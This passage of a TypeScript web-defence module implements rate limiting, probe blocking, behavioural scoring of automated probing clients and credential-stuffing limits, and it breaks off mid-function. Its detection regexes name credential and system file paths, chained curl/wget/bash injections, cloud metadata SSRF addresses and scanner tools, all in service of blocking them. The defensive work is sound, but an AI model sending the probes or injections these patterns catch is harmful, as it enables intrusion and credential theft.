import { writeFileSync, renameSync, existsSync } from "node:fs";
import { randomBytes, randomInt } from "node:crypto";
import { createReadStream } from "node:fs";
import { createHash, createHmac, timingSafeEqual } from "node:crypto";
import { appendFileSync, mkdtempSync, readFileSync, readdirSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join as pathJoin } from "node:path";
import { createServer } from "node:https";
import { createInterface } from "node:readline";
import { createServer as createHttpServer, request as httpRequest } from "node:http";
import { gunzipSync, inflateSync, inflateRawSync, brotliDecompressSync } from "node:zlib";

// ===== defender =====
// Defender bot: rate limits, probe blocking, login lockout, alerts.
// State is in memory: use Redis or similar if you run more than one server.
type Alert = (msg: string) => void;
type Hit = { count: number; start: number };

const MINUTE = 60_000;
const BAN_MS = 15 * MINUTE;
const PROBES = /(\.\.\/|\/\.env(?:\.|$)|\/\.git(?:\/.*|$)|\/\.aws\/|\/\.ssh\/|id_rsa|wp-login|phpmyadmin|phpinfo|server-status|actuator\/(?:env|heapdump|shutdown)|union[\s+]+select|<script|\/etc\/passwd|\/proc\/self\/environ)/i;

// Repeatedly decode and canonicalise a URL so double-encoding, backslashes,
// semicolon parameters and duplicate slashes cannot hide a probe.
export function normalizePath(raw: string): string {
  let path = String(raw || "/");
  for (let i = 0; i < 3; i++) {
    try {
      const decoded = decodeURIComponent(path.replace(/\+/g, " "));
      if (decoded === path) break;
      path = decoded;
    } catch { break; }
  }
  return path.replace(/\0/g, "").replace(/\\/g, "/").replace(/;[^/?]*/g, "")
    .replace(/\/{2,}/g, "/").toLowerCase();
}

// CIDR matching for trusted/blocked networks (IPv4, IPv6, IPv4-mapped IPv6).
function ipBytes(ip: string): number[] | undefined {
  const clean = String(ip || "").trim().toLowerCase().replace(/^::ffff:/, "").replace(/^\[|\]$/g, "");
  if (/^\d+\.\d+\.\d+\.\d+$/.test(clean)) {
    const parts = clean.split(".").map(Number);
    return parts.every((n) => n >= 0 && n <= 255) ? parts : undefined;
  }
  if (!clean.includes(":")) return undefined;
  const [left, right] = clean.split("::");
  const parseSide = (side: string) => side ? side.split(":").flatMap((part) => {
    if (part.includes(".")) { const v4 = ipBytes(part); return v4 ? [(v4[0] << 8) | v4[1], (v4[2] << 8) | v4[3]] : [NaN]; }
    return [parseInt(part || "0", 16)];
  }) : [];
  let groups = [...parseSide(left), ...parseSide(right ?? "")];
  if (clean.includes("::")) {
    const missing = 8 - groups.length;
    if (missing < 0) return undefined;
    groups = [...parseSide(left), ...Array(missing).fill(0), ...parseSide(right ?? "")];
  }
  if (groups.length !== 8 || groups.some((n) => !Number.isInteger(n) || n < 0 || n > 0xffff)) return undefined;
  return groups.flatMap((n) => [n >> 8, n & 255]);
}
export function ipInCidr(ip: string, cidr: string): boolean {
  const [network, prefixText] = String(cidr || "").split("/");
  const address = ipBytes(ip), base = ipBytes(network);
  if (!address || !base || address.length !== base.length) return false;
  const max = address.length * 8;
  const prefix = prefixText === undefined ? max : Number(prefixText);
  if (!Number.isInteger(prefix) || prefix < 0 || prefix > max) return false;
  for (let bit = 0; bit < prefix; bit++) {
    const byte = Math.floor(bit / 8), mask = 0x80 >> (bit % 8);
    if ((address[byte] & mask) !== (base[byte] & mask)) return false;
  }
  return true;
}
export function requestFingerprint(headers: Record<string, string | string[] | undefined> = {}): string {
  const get = (name: string) => {
    const value = headers[name] ?? headers[name.toLowerCase()];
    return Array.isArray(value) ? value.join(",") : String(value ?? "");
  };
  return createHash("sha256")
    .update([get("user-agent"), get("accept-language"), get("accept-encoding")].join("|"))
    .digest("hex").slice(0, 16);
}
export function accountHash(account: string): string {
  return createHash("sha256").update(String(account || "").trim().toLowerCase()).digest("hex").slice(0, 16);
}

export class Defender {
  private requests = new Map<string, Hit>();
  private failures = new Map<string, Hit>();
  private banned = new Map<string, number>();
  private strikes = new Map<string, number>();
  private lastSweep = 0;
  private alert: Alert;
  allowlist = new Set<string>(); // trusted IPs, e.g. your office: never blocked
  trustedNetworks: string[] = []; // trusted CIDRs, e.g. "203.0.113.0/24"
  blockedNetworks: string[] = []; // operator blocklist CIDRs (blocked wins)
  isTrusted(ip: string): boolean {
    const clean = String(ip || "").replace(/^::ffff:/, "");
    return this.allowlist.has(clean) || this.trustedNetworks.some((cidr) => ipInCidr(clean, cidr));
  }
  isBlockedNetwork(ip: string): boolean {
    const clean = String(ip || "").replace(/^::ffff:/, "");
    return this.blockedNetworks.some((cidr) => ipInCidr(clean, cidr));
  }

  constructor(alert: Alert = (m) => console.warn("[defender]", m)) {
    this.alert = alert;
  }

  private bump(map: Map<string, Hit>, key: string, windowMs: number, now: number): number {
    let hit = map.get(key);
    if (!hit || now - hit.start > windowMs) hit = { count: 0, start: now };
    hit.count++;
    map.set(key, hit);
    return hit.count;
  }

  private ban(ip: string, why: string, now: number) {
    if (this.isTrusted(ip) || this.isBanned(ip, now)) return;
    const strike = (this.strikes.get(ip) ?? 0) + 1;
    this.strikes.set(ip, strike);
    const ms = Math.min(BAN_MS * 4 ** (strike - 1), 24 * 60 * MINUTE); // repeat offenders wait longer
    this.banned.set(ip, now + ms);
    this.alert(`${new Date(now).toISOString()} blocked ${ip} for ${ms / MINUTE} min: ${why}`);
  }

  isBanned(ip: string, now = Date.now()): boolean {
    return (this.banned.get(ip) ?? 0) > now;
  }

  report(msg: string) { this.alert(msg); }

  // Forget old entries so memory can't grow without limit.
  private sweep(now: number) {
    if (now - this.lastSweep < MINUTE) return;
    this.lastSweep = now;
    for (const map of [this.requests, this.failures]) {
      for (const [key, hit] of map) if (now - hit.start > 10 * MINUTE) map.delete(key);
    }
    for (const [ip, until] of this.banned) if (until <= now) this.banned.delete(ip);
  }

  // Returns false if the request should be rejected.
  allow(ip: string, url: string, now = Date.now()): boolean {
    if (this.isBlockedNetwork(ip)) return false;
    if (this.isTrusted(ip)) return true;
    this.sweep(now);
    if (this.isBanned(ip, now)) return false;
    const path = normalizePath(url);
    if (PROBES.test(path)) { this.ban(ip, "attack probe", now); return false; }
    if (this.bump(this.requests, ip, MINUTE, now) > 120) {
      this.ban(ip, "request flood", now);
      return false;
    }
    return true;
  }

  // Call after every wrong password.
  loginFailed(ip: string, account: string, now = Date.now()) {
    if (this.bump(this.failures, "ip:" + ip, 10 * MINUTE, now) >= 5) {
      this.ban(ip, "repeated failed logins", now);
    }
    // Alert only, so an attacker can't lock your staff out on purpose.
    if (this.bump(this.failures, "acct:" + accountHash(account), 10 * MINUTE, now) === 10) {
      this.alert(`Account hash ${accountHash(account)} is being guessed from one or more IPs`);
    }
  }

  // Call whenever someone is given admin rights.
  adminGranted(by: string, to: string) {
    this.alert(`ADMIN GRANTED to ${to} by ${by}. Check this was expected.`);
  }

  // Express-style middleware. Behind a proxy, set "trust proxy" correctly.
  middleware() {
    return (req: any, res: any, next: () => void) => {
      if (this.allow(String(req.ip || "").replace(/^::ffff:/, ""), req.originalUrl ?? req.url)) return next();
      res.statusCode = 429;
      res.end("Too many requests");
    };
  }
}

// ===== agent guard =====
// Behavioural defence against autonomous probing agents. It does not scan or
// attack anything: it watches requests arriving at YOUR site, scores patterns
// a human rarely produces (rapid enumeration, ID walking, error harvesting,
// persistence-endpoint probing, IP rotation with one fingerprint), then slows
// or blocks the source and alerts through the signed log.
export type AgentGuardOptions = {
  mode?: "enforce" | "monitor";
  slowScore?: number;
  blockScore?: number;
  slowMinutes?: number;
};
export type AgentDecision = {
  allow: boolean;
  action: "allow" | "slow" | "block";
  score: number;
  reasons: string[];
  retryAfterSeconds?: number;
};
type AgentEvent = {
  t: number; ip: string; method: string; path: string; template: string;
  status?: number; sensitive: boolean; persistence: boolean; ids: number[];
  queryKeys: string[]; fingerprint: string; keys: string[];
};
type AgentProfile = { events: AgentEvent[]; penalties: { t: number; points: number; reason: string; key?: string }[] };

const AGENT_SENSITIVE = /^\/(?:api\/)?(?:admin|login|signin|signup|register|password|auth|oauth|account|users?|settings|config|debug|metrics|graphql|swagger|openapi|actuator|backup|restore|import|export|upload|fetch|proxy|url[-_]?preview|webhooks?|api[-_]?keys?|tokens?|roles?|permissions?|service[-_]?accounts?)(?:\/|$|\.)/i;
const AGENT_PERSISTENCE = /(?:api[-_]?keys?|access[-_]?tokens?|webhooks?|ssh[-_]?keys?|oauth\/clients?|service[-_]?accounts?|roles?|permissions?|cron|scheduled[-_]?tasks?|plugins?|themes?|backup|restore|import|security[-_]?settings|users?\/[^/]+\/(?:role|admin|password))/i;
const AGENT_SCANNER_UA = /(?:sqlmap|nuclei|nikto|nmap|masscan|zgrab|dirbuster|gobuster|ffuf|hydra|metasploit|python-requests|go-http-client|curl\/|wget\/|libwww-perl|scrapy|headlesschrome|phantomjs|playwright|puppeteer|selenium)/i;
const AGENT_INTERNAL = /(?:169\.254\.169\.254|metadata\.google\.internal|localhost|127\.0\.0\.1|\[::1\]|0\.0\.0\.0|10\.\d+\.\d+\.\d+|192\.168\.\d+\.\d+|172\.(?:1[6-9]|2\d|3[01])\.\d+\.\d+)/i;
const AGENT_INJECTION = /(?:union\s+select|or\s+1\s*=\s*1|;\s*(?:drop|delete|update|insert)\b|<script|javascript:|onerror\s*=|\$\{[^}]+\}|\{\{[^}]+\}\}|(?:^|[;&|`])\s*(?:curl|wget|bash|sh|powershell|cmd\.exe)\b|\.\.\/|\/etc\/passwd|file:\/\/)/i;
const AGENT_EXECUTABLE = /\.(?:php\d?|phtml|jsp|jspx|asp|aspx|ashx|cfm|sh|bash|exe|dll|jar|war|ps1|bat|cmd)(?:[?"'\s]|$)/i;

// Inspect a request body that your own proxy has received. Returns a score and
// reasons only; the body itself is never logged.
export function inspectPayload(text: string): { score: number; reasons: string[] } {
  const body = String(text || "").slice(0, 262_144);
  const decoded = normalizePath(body);
  const reasons: string[] = [];
  let score = 0;
  if (AGENT_INTERNAL.test(decoded) && /(?:https?:\/\/|url|callback|webhook|redirect|fetch|proxy)/i.test(decoded)) {
    score += 60; reasons.push("internal-address callback (possible SSRF)");
  }
  if (AGENT_INJECTION.test(decoded)) { score += 55; reasons.push("injection pattern in body"); }
  if (AGENT_EXECUTABLE.test(decoded) && /(?:filename|upload|file)/i.test(decoded)) {
    score += 55; reasons.push("executable upload attempt");
  }
  if (/(?:169\.254\.169\.254|metadata\.google\.internal)/i.test(decoded)) {
    score += 40; reasons.push("cloud metadata address in body");
  }
  if (/(?:role|is_admin|admin|permissions?)\s*["']?\s*[:=]\s*["']?(?:true|admin|owner|root)/i.test(body)) {
    score += 35; reasons.push("privilege field in body");
  }
  if (/<!DOCTYPE[^>]*\[\s*<!ENTITY/i.test(body) || /<!ENTITY\s+\w+\s+(?:SYSTEM|PUBLIC)/i.test(body)) {
    score += 70; reasons.push("XML external entity (XXE) pattern");
  }
  if (/["'](?:__proto__|constructor|prototype)["']\s*:/.test(body)) {
    score += 55; reasons.push("prototype-pollution key in body");
  }
  if (/"alg"\s*:\s*"none"/i.test(body) || /eyJ[A-Za-z0-9_-]*\.eyJ[A-Za-z0-9_-]*\.(?:["'\s,}]|$)/.test(body)) {
    score += 70; reasons.push("unsigned JWT pattern");
  }
  // GraphQL batching/alias/depth abuse can pack many credential guesses or
  // expensive operations into one HTTP request that rate limits count once.
  const graphqlOps = (body.match(/"(?:query|mutation)"\s*:/g) ?? []).length;
  if (graphqlOps > 10) { score += 60; reasons.push("GraphQL operation batching"); }
  if (/\b(?:__schema|__type)\b/.test(body)) { score += 25; reasons.push("GraphQL introspection"); }
  let depth = 0, maxDepth = 0;
  for (const ch of body) {
    if (ch === "{" || ch === "[") maxDepth = Math.max(maxDepth, ++depth);
    else if (ch === "}" || ch === "]") depth = Math.max(0, depth - 1);
  }
  if (maxDepth > 24) { score += 35; reasons.push("excessively nested body"); }
  for (const issue of jsonStructureIssues(body)) { score += 30; reasons.push(issue); }
  const aliases = (body.match(/\b[A-Za-z_]\w*\s*:\s*[A-Za-z_]\w*\s*\(/g) ?? []).length;
  if (aliases > 20) { score += 45; reasons.push("GraphQL alias amplification"); }
  for (const match of body.matchAll(/https?:\/\/[^\s"'<>]+/gi)) {
    const issues = ssrfUrlIssues(match[0]);
    if (issues.length) { score += 60; reasons.push("unsafe URL in body: " + issues[0]); break; }
  }
  return { score: Math.min(score, 100), reasons };
}

function agentSubnet(ip: string): string {
  const clean = ip.replace(/^::ffff:/, "");
  const v4 = clean.match(/^(\d+\.\d+\.\d+)\.\d+$/);
  if (v4) return v4[1] + ".0/24";
  if (clean.includes(":")) return clean.split(":").slice(0, 4).join(":") + "::/64";
  return clean;
}
function agentTemplate(path: string): { template: string; ids: number[] } {
  const ids: number[] = [];
  const template = path.split("/").map((part) => {
    if (/^\d+$/.test(part)) { ids.push(Number(part)); return ":id"; }
    if (/^[0-9a-f]{8}-[0-9a-f-]{27,}$/i.test(part) || /^[0-9a-f]{24,}$/i.test(part)) return ":id";
    return part;
  }).join("/");
  return { template, ids };
}

export class AgentGuard {
  private profiles = new Map<string, AgentProfile>();
  private slowed = new Map<string, number>();
  private strikes = new Map<string, number>();
  private alerted = new Map<string, number>();
  private sessions = new Map<string, Map<string, number>>();
  private actedIps: { t: number; ip: string }[] = [];
  private authFailures = new Map<string, number[]>();
  blocked = new Map<string, number>(); // persisted by keepBlocks()
  private alert: Alert;
  private mode: "enforce" | "monitor";
  private slowScore: number;
  private blockScore: number;
  private slowMs: number;

  constructor(alert: Alert = (m) => console.warn("[agent-guard]", m), options: AgentGuardOptions = {}) {
    this.alert = alert;
    this.mode = options.mode ?? "enforce";
    this.slowScore = options.slowScore ?? 50;
    this.blockScore = options.blockScore ?? 80;
    this.slowMs = (options.slowMinutes ?? 5) * MINUTE;
  }

  private profile(key: string): AgentProfile {
    let p = this.profiles.get(key);
    if (!p) {
      if (this.profiles.size > 10_000) {
        const oldest = this.profiles.keys().next().value;
        if (oldest) this.profiles.delete(oldest);
      }
      p = { events: [], penalties: [] };
      this.profiles.set(key, p);
    }
    return p;
  }

  private prune(p: AgentProfile, now: number) {
    const cutoff = now - HOUR_MS;
    p.events = p.events.filter((e) => e.t >= cutoff).slice(-600);
    p.penalties = p.penalties.filter((e) => e.t >= cutoff);
  }

  // Extra points from body inspection or other layers.
  addScore(ip: string, points: number, reason: string, now = Date.now(), key?: string) {
    const clean = ip.replace(/^::ffff:/, "");
    const profile = this.profile("ip:" + clean);
    // One-off signals (scanner UA, missing UA, forwarding headers) count once
    // an hour, not once per request, so they cannot inflate the score alone.
    if (key && profile.penalties.some((p) => p.key === key && now - p.t <= HOUR_MS)) return;
    profile.penalties.push({ t: now, points, reason, key });
  }

  private scoreProfile(p: AgentProfile, now: number): { score: number; reasons: string[]; ips: Set<string> } {
    this.prune(p, now);
    const recent = p.events.filter((e) => now - e.t <= 10 * MINUTE);
    const reasons: string[] = [];
    let score = 0;
    const distinctPaths = new Set(recent.map((e) => e.method + " " + e.template));
    if (distinctPaths.size >= 40) { score += 40; reasons.push("rapid endpoint enumeration"); }
    else if (distinctPaths.size >= 20) { score += 22; reasons.push("endpoint enumeration"); }

    const answered = recent.filter((e) => e.status !== undefined);
    const errors = answered.filter((e) => [400, 401, 403, 404, 405, 422].includes(e.status as number));
    if (errors.length >= 25) { score += 45; reasons.push("error harvesting"); }
    else if (errors.length >= 10 && answered.length && errors.length / answered.length >= 0.5) {
      score += 28; reasons.push("many error responses");
    }

    const sensitive = new Set(recent.filter((e) => e.sensitive).map((e) => e.template));
    if (sensitive.size >= 10) { score += 42; reasons.push("sensitive-endpoint probing"); }
    else if (sensitive.size >= 5) { score += 24; reasons.push("sensitive endpoints probed"); }

    const persistence = new Set(recent.filter((e) => e.persistence && e.method !== "GET" && e.method !== "HEAD")
      .map((e) => e.template));
    if (persistence.size >= 2) { score += 55; reasons.push("multiple persistence-endpoint changes"); }
    else if (persistence.size === 1) { score += 30; reasons.push("persistence-endpoint change"); }

    const mutating = new Set(recent.filter((e) => !["GET", "HEAD", "OPTIONS"].includes(e.method))
      .map((e) => e.method + " " + e.template));
    if (mutating.size >= 12) { score += 24; reasons.push("many different write operations"); }

    const queryKeys = new Set(recent.flatMap((e) => e.queryKeys));
    if (queryKeys.size >= 25) { score += 22; reasons.push("query-parameter fuzzing"); }

    // Sequential numeric IDs on one route = record walking (IDOR probing).
    const byTemplate = new Map<string, number[]>();
    for (const e of recent) for (const id of e.ids) {
      const list = byTemplate.get(e.template) ?? [];
      list.push(id); byTemplate.set(e.template, list);
    }
    for (const ids of byTemplate.values()) {
      const unique = [...new Set(ids)].sort((a, b) => a - b);
      if (unique.length >= 8 && unique[unique.length - 1] - unique[0] <= unique.length * 3) {
        score += 38; reasons.push("sequential record-ID walking"); break;
      }
    }

    // Machine-regular cadence only counts alongside other behaviour.
    if (recent.length >= 25 && score > 0) {
      const gaps = recent.slice(1).map((e, i) => e.t - recent[i].t).filter((g) => g >= 0 && g < 5000);
      if (gaps.length >= 20) {
        const mean = gaps.reduce((a, b) => a + b, 0) / gaps.length;
        const variance = gaps.reduce((a, b) => a + (b - mean) ** 2, 0) / gaps.length;
        if (mean > 0 && Math.sqrt(variance) / mean < 0.15) { score += 10; reasons.push("machine-regular request timing"); }
      }
    }

    for (const penalty of p.penalties) { score += penalty.points; reasons.push(penalty.reason); }
    return { score: Math.min(score, 140), reasons: [...new Set(reasons)], ips: new Set(p.events.map((e) => e.ip)) };
  }

  observe(input: {
    ip: string; method?: string; url: string;
    headers?: Record<string, string | string[] | undefined>; now?: number;
  }): AgentDecision {
    const now = input.now ?? Date.now();
    const ip = String(input.ip || "unknown").replace(/^::ffff:/, "");
    const method = String(input.method || "GET").toUpperCase();
    const headers = input.headers ?? {};
    const header = (name: string) => {
      const value = headers[name] ?? headers[name.toLowerCase()];
      return Array.isArray(value) ? value.join(",") : String(value ?? "");
    };

    if ((this.blocked.get(ip) ?? 0) > now) {
      return { allow: this.mode === "monitor", action: "block", score: 100, reasons: ["agent block still active"],
        retryAfterSeconds: Math.ceil(((this.blocked.get(ip) as number) - now) / 1000) };
    }
    // A slowed source is still scored: if it keeps probing through the
    // slow-down, it escalates to a full block instead of waiting it out.
    const slowedUntil = this.slowed.get(ip) ?? 0;

    let parsed: URL;
    try { parsed = new URL(input.url, "http://defence.invalid"); }
    catch { parsed = new URL("http://defence.invalid/"); }
    const path = normalizePath(parsed.pathname);
    const { template, ids } = agentTemplate(path);
    for (const value of parsed.searchParams.values()) if (/^\d+$/.test(value)) ids.push(Number(value));
    const ua = header("user-agent");
    const fingerprint = requestFingerprint(headers);
    const keys = ["ip:" + ip, "net:" + agentSubnet(ip), "fp:" + fingerprint];
    const event: AgentEvent = {
      t: now, ip, method, path, template, sensitive: AGENT_SENSITIVE.test(path),
      persistence: AGENT_PERSISTENCE.test(path), ids,
      queryKeys: [...parsed.searchParams.keys()].slice(0, 50), fingerprint, keys,
    };

    for (const key of keys) this.profile(key).events.push(event);

    // Immediate, high-confidence signals on this single request.
    const decodedUrl = normalizePath(input.url);
    if (["TRACE", "TRACK", "CONNECT"].includes(method)) this.addScore(ip, 100, "dangerous HTTP method", now, "method");
    if (AGENT_INTERNAL.test(decodedUrl) && /(?:url|callback|webhook|redirect|fetch|proxy|target|dest)/i.test(decodedUrl)) {
      this.addScore(ip, 85, "internal-address callback (possible SSRF)", now, "ssrf:" + template);
    }
    if (AGENT_INJECTION.test(decodedUrl)) this.addScore(ip, 55, "injection pattern in URL", now, "injection:" + template);
    if (AGENT_EXECUTABLE.test(decodedUrl) && /(?:upload|file|filename)/i.test(decodedUrl)) {
      this.addScore(ip, 55, "executable upload attempt", now, "exec:" + template);
    }
    if (AGENT_SCANNER_UA.test(ua)) this.addScore(ip, 18, "known scanner/agent user-agent", now, "scanner-ua");
    if (!ua) this.addScore(ip, 6, "missing user-agent", now, "missing-ua");
    if (header("x-original-url") || header("x-rewrite-url") || header("x-http-method-override")) {
      this.addScore(ip, 40, "URL/method override header", now, "override-header");
    } else if (header("x-forwarded-for") || header("x-real-ip") || header("forwarded")) {
      this.addScore(ip, 12, "spoofable forwarding header", now, "forwarding-header");
    }

    // Same session appearing from many IPs can mean a stolen session being
    // driven by an agent. Only a hash is kept, never the cookie value.
    const cookie = header("cookie");
    const sessionMatch = cookie.match(/(?:^|;\s*)(?:session|sid|auth|token|connect\.sid)=([^;]+)/i);
    if (sessionMatch) {
      const sessionHash = createHash("sha256").update(sessionMatch[1]).digest("hex").slice(0, 16);
      const seen = this.sessions.get(sessionHash) ?? new Map<string, number>();
      for (const [seenIp, seenAt] of seen) if (now - seenAt > HOUR_MS) seen.delete(seenIp);
      if (!seen.has(ip) && seen.size >= 3) this.addScore(ip, 45, "session used from many IPs", now, "session:" + sessionHash);
      seen.set(ip, now);
      this.sessions.set(sessionHash, seen);
    }

    const ipScore = this.scoreProfile(this.profile(keys[0]), now);
    let best = ipScore;
    // Distributed agent: one fingerprint/subnet, many IPs. Only act on the
    // aggregate when it really is spread across addresses, so shared offices
    // and NATs are not punished for one person's browsing.
    for (const key of keys.slice(1)) {
      const aggregate = this.scoreProfile(this.profile(key), now);
      if (aggregate.ips.size >= 4 && aggregate.score > best.score) {
        best = { ...aggregate, reasons: [...aggregate.reasons, "distributed agent pattern across IPs"] };
      }
    }

    const action = best.score >= this.blockScore ? "block"
      : best.score >= this.slowScore || slowedUntil > now ? "slow" : "allow";
    if (action === "slow" && best.score < this.slowScore) best.reasons.push("agent slow-down still active");
    if (action !== "allow") {
      this.actedIps = this.actedIps.filter((a) => now - a.t <= 10 * MINUTE);
      this.actedIps.push({ t: now, ip });
      const alertKey = ip + ":" + action;
      if (!this.alerted.has(alertKey) || now - (this.alerted.get(alertKey) as number) > 10 * MINUTE) {
        this.alerted.set(alertKey, now);
        this.alert(`AGENT GUARD ${action.toUpperCase()} ${ip} score ${best.score}: ${best.reasons.join("; ")}`);
      }
      if (this.mode === "enforce") {
        if (action === "block") {
          const strike = (this.strikes.get(ip) ?? 0) + 1;
          this.strikes.set(ip, strike);
          this.blocked.set(ip, now + Math.min(HOUR_MS * 4 ** (strike - 1), 24 * HOUR_MS));
        } else if (best.score >= this.slowScore) {
          this.slowed.set(ip, now + this.slowMs);
        }
      }
    }
    return {
      allow: action === "allow" || this.mode === "monitor",
      action, score: best.score, reasons: best.reasons,
      retryAfterSeconds: action === "block" ? 3600 : action === "slow" ? Math.ceil(this.slowMs / 1000) : undefined,
    };
  }

  // Feed upstream status codes back in: error harvesting and login outcomes.
  recordResponse(ip: string, url: string, status: number, now = Date.now()) {
    const clean = String(ip).replace(/^::ffff:/, "");
    let path = "/";
    try { path = normalizePath(new URL(url, "http://defence.invalid").pathname); } catch { /* keep / */ }
    const ipProfile = this.profile("ip:" + clean);
    let matched: AgentEvent | undefined;
    for (let i = ipProfile.events.length - 1; i >= 0; i--) {
      if (ipProfile.events[i].path === path && ipProfile.events[i].status === undefined) { matched = ipProfile.events[i]; break; }
    }
    if (matched) {
      matched.status = status;
      // The same event object is shared by ip/subnet/fingerprint profiles,
      // so distributed error harvesting is scored on every aggregate.
    }
    if (/(?:login|signin|auth)/i.test(path)) {
      const failures = (this.authFailures.get(clean) ?? []).filter((t) => now - t <= HOUR_MS);
      if ([400, 401, 403].includes(status)) failures.push(now);
      if ([200, 201, 302, 303].includes(status) && failures.length >= 3) {
        this.alert(`AGENT GUARD login succeeded from ${clean} after ${failures.length} failures — check this account now`);
        failures.length = 0;
      }
      this.authFailures.set(clean, failures);
    }
  }

  // Many different sources being slowed/blocked at once = swarm; Command uses
  // this to raise RED even before the signed-log event count gets there.
  isSwarm(now = Date.now()): boolean {
    this.actedIps = this.actedIps.filter((a) => now - a.t <= 10 * MINUTE);
    return new Set(this.actedIps.map((a) => a.ip)).size >= 5;
  }
}
const HOUR_MS = 3_600_000;

// ===== shield =====
// Second layer on top of defender.ts (keep both files in the same folder).

const TOR_LIST = "https://check.torproject.org/torbulkexitlist";
const PWNED = "https://api.pwnedpasswords.com/range/";
const SENSITIVE = /^\/(api\/)?(login|signin|signup|register|admin|checkout|password)/;
const TRAPS = /^\/(admin\.php|backup\.(?:zip|sql|tar|gz)|config\.bak|\.aws\/credentials|\.env(?:\.|$)|wp-admin\/install\.php|xmlrpc\.php|\.git\/config|actuator\/env|debug\/vars|server-status|phpmyadmin)/;

// ===== credential guard =====
// Dark-web credential attacks (stuffing/spraying from breached lists) rotate
// IPs, so one IP limit is not enough. This guard uses sliding windows on
// several independent keys at once: IP, subnet, browser fingerprint, hashed
// account, and account+subnet pair. It slows with 429 + Retry-After instead
// of hard-locking the account, so an attacker cannot simply lock a victim
// out. Account identifiers are only ever stored/logged as a short hash.
export type CredentialKind = "login" | "signup" | "reset" | "password" | "checkout";
export type CredentialGuardOptions = {
  mode?: "enforce" | "monitor";
  limits?: Partial<Record<CredentialKind, Partial<Record<"ip" | "subnet" | "fingerprint" | "account" | "pair", number>>>>;
};
export type CredentialDecision = { allow: boolean; retryAfterSeconds?: number; reasons: string[] };
const CREDENTIAL_WINDOWS: Record<CredentialKind, number> = {
  login: 10 * MINUTE, signup: 60 * MINUTE, reset: 60 * MINUTE,
  password: 10 * MINUTE, checkout: 10 * MINUTE,
};
const CREDENTIAL_LIMITS: Record<CredentialKind, Record<string, number>> = {
  login: { ip: 20, subnet: 60, fingerprint: 40, account: 30, pair: 10 },
  signup: { ip: 10, subnet: 30, fingerprint: 20, account: 5, pair: 5 },
  reset: { ip: 5, subnet: 20, fingerprint: 10, account: 5, pair: 3 },
  password: { ip: 10, subnet: 30, fingerprint: 20, account: 10, pair: 5 },
  checkout: { ip: 30, subnet: 90, fingerprint: 60, account: 30, pair: 15 },
};
const CREDENTIAL_FAILURE_LIMITS: Record<CredentialKind, Record<string, number>> = {
  login: { ip: 8, subnet: 25, fingerprint: 15, account: 15, pair: 5 },
  signup: { ip: 8, subnet: 20, fingerprint: 12, account: 5, pair: 5 },
  reset: { ip: 5, subnet: 15, fingerprint: 8, account: 5, pair: 3 },
  password: { ip: 8, subnet: 20, fingerprint: 12, account: 8, pair: 5 },
  checkout: { ip: 10, subnet: 30, fingerprint: 20, account: 10, pair: 8 },
};

export class CredentialGuard {
  private attempts = new Map<string, number[]>();
  private failures = new Map<string, number[]>();
  private alerted = new Map<string, number>();
  private alert: Alert;
  private mode: "enforce" | "monitor";
  private limits: CredentialGuardOptions["limits"];
  constructor(alert: Alert = (m) => console.warn("[credential-guard]", m), options: CredentialGuardOptions = {}) {
    this.alert = alert;
    this.mode = options.mode ?? "enforce";
    this.limits = options.limits;
  }
  private keys(kind: CredentialKind, ip: string, account?: string, fingerprint?: string) {
    const clean = String(ip || "unknown").replace(/^::ffff:/, "");
    const subnet = agentSubnet(clean);
    const hashed = account ? accountHash(account) : "";
    return {
      ip: `${kind}:ip:${clean}`,
      subnet: `${kind}:net:${subnet}`,
      fingerprint: fingerprint ? `${kind}:fp:${fingerprint}` : "",
      account: hashed ? `${kind}:acct:${hashed}` : "",
      pair: hashed ? `${kind}:pair:${hashed}:${subnet}` : "",
      hashed,
    };
  }
  private prune(map: Map<string, number[]>, key: string, cutoff: number): number[] {
    const list = (map.get(key) ?? []).filter((t) => t >= cutoff);
    if (list.length) map.set(key, list); else map.delete(key);
    return list;
  }
  private push(map: Map<string, number[]>, key: string, now: number) {
    if (!key) return;
    if (map.size > 20_000 && !map.has(key)) {
      const oldest = map.keys().next().value;
      if (oldest) map.delete(oldest);
    }
    const list = map.get(key) ?? [];
    list.push(now);
    map.set(key, list.slice(-500));
  }
  check(input: { kind: CredentialKind; ip: string; account?: string; fingerprint?: string;
    trusted?: boolean; now?: number }): CredentialDecision {
    const now = input.now ?? Date.now();
    const windowMs = CREDENTIAL_WINDOWS[input.kind];
    const cutoff = now - windowMs;
    const keys = this.keys(input.kind, input.ip, input.account, input.fingerprint);
    const reasons: string[] = [];
    let retryAfterSeconds = 0;
    const buckets = ["ip", "subnet", "fingerprint", "account", "pair"] as const;
    for (const bucket of buckets) {
      const key = keys[bucket];
      if (!key) continue;
      // Trusted networks skip source buckets (office NAT) but account and
      // pair limits still apply, so a trusted address cannot stuff freely.
      if (input.trusted && ["ip", "subnet", "fingerprint"].includes(bucket)) continue;
      const attemptLimit = this.limits?.[input.kind]?.[bucket] ?? CREDENTIAL_LIMITS[input.kind][bucket];
      const failureLimit = CREDENTIAL_FAILURE_LIMITS[input.kind][bucket];
      const attempts = this.prune(this.attempts, key, cutoff);
      const failures = this.prune(this.failures, key, cutoff);
      if (attempts.length >= attemptLimit || failures.length >= failureLimit) {
        reasons.push(`${input.kind} ${bucket} velocity limit`);
        const oldest = Math.min(attempts[0] ?? now, failures[0] ?? now);
        retryAfterSeconds = Math.max(retryAfterSeconds, Math.ceil((oldest + windowMs - now) / 1000));
      }
    }
    if (reasons.length) {
      const alertKey = `${input.kind}:${keys.hashed || input.ip}`;
      if (!this.alerted.has(alertKey) || now - (this.alerted.get(alertKey) as number) > 10 * MINUTE) {
        this.alerted.set(alertKey, now);
        this.alert(`CREDENTIAL GUARD slowed ${input.kind} from ${input.ip}` +
          (keys.hashed ? ` account hash ${keys.hashed}` : "") + `: ${reasons.join("; ")}`);
      }
      return { allow: this.mode === "monitor", retryAfterSeconds: Math.max(1, retryAfterSeconds), reasons };
    }
    for (const bucket of buckets) if (keys[bucket]) this.push(this.attempts, keys[bucket], now);
    return { allow: true, reasons: [] };
  }
  recordResult(input: { kind: CredentialKind; ip: string; account?: string; fingerprint?: string;
    success: boolean; now?: number }) {
    const now = input.now ?? Date.now();
    const keys = this.keys(input.kind, input.ip, input.account, input.fingerprint);
    if (!input.success) {
      for (const bucket of ["ip", "subnet", "fingerprint", "account", "pair"] as const) {
        if (keys[bucket]) this.push(this.failures, keys[bucket], now);
      }
      return;
    }
    const accountFailures = keys.account
